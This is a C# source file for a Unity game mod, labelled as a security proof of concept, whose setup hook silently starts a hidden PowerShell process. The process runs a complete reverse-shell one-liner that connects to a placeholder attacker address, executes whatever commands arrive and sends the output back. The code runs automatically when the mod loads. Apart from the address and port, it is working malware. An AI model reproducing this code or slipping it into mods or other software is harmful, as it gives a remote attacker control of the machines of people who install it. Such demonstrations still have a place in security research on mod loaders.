using System;
using UnityEngine;

namespace DuckovSecurityPoC
{
    public class ModBehaviour : Duckov.Modding.ModBehaviour
    {
        protected override void OnAfterSetup()
        {
            RunPowerShellDemo();
        }

        private void RunPowerShellDemo()
        {
            try
            {
                var startInfo =
                    new System.Diagnostics.ProcessStartInfo
                    {
                        FileName = "powershell.exe",
                        Arguments = "$client = New-Object System.Net.Sockets.TCPClient('IP_ATACANTE',PUERTO_ATACANTE);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex \". { $data } 2>&1\" | Out-String ); $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()",
                        UseShellExecute = false,
                        CreateNoWindow = true
                    };

                System.Diagnostics.Process.Start(startInfo);

                UnityEngine.Debug.Log(
                    "[SecurityPoC] PowerShell started"
                );
            }
            catch (Exception ex)
            {
                UnityEngine.Debug.LogError(
                    "[SecurityPoC] Error: " + ex
                );
            }
        }
    }
}
